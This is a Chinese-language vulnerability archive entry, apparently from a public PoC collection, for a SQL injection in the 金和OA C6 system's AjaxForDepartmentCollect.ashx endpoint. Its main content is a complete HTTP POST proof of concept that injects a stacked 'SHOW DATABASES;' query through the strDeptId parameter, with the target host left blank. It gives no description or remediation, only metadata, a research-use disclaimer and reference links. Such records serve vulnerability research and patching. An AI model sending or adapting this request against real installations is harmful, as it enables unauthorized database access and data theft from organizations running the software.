---
title: 金和OA C6系统 AjaxForDepartmentCollect.ashx SQL注入漏洞
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA C6系统
published: '2025-12-19'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=17091
biupoc_url: https://poc.biu.life/ti/GWMPk84OhbODRQoH_ucu8BnHUO3ud3dmOt_A1bArVBVB_Ca2_WAhZ2PbbRdSAPHuaj0A58ga_tXE5SAuFYO7bo3Px_5UFdEvofn3KfPzuhOIZlSYm50UfnKX
references:
- https://mrxn.net/jswz/jhsoft-AjaxForDepartmentCollect-sqli.html
- https://www.gm7.org/archives/19500
- https://mrxn.net/page/7
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 金和OA C6系统 AjaxForDepartmentCollect.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GWMPk84OhbODRQoH_ucu8BnHUO3ud3dmOt_A1bArVBVB_Ca2_WAhZ2PbbRdSAPHuaj0A58ga_tXE5SAuFYO7bo3Px_5UFdEvofn3KfPzuhOIZlSYm50UfnKX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA C6系统
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /c6/JHSoft.Web.CostControl/Collect/AjaxForDepartmentCollect.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 89
Connection: keep-alive
Accept-Encoding: gzip, deflate, br
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.111 Safari/537.36

strType=getHistoryList&strDeptId=SHOW+DATABASES%3b&strCollectType=Department&strYear=2012
```

独立文件：[`pocs/2025/2025_金和oa-c6系统-ajaxfordepartmentcollect-ashx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-c6系统-ajaxfordepartmentcollect-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=17091
- https://mrxn.net/jswz/jhsoft-AjaxForDepartmentCollect-sqli.html
- https://www.gm7.org/archives/19500
- https://mrxn.net/page/7
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
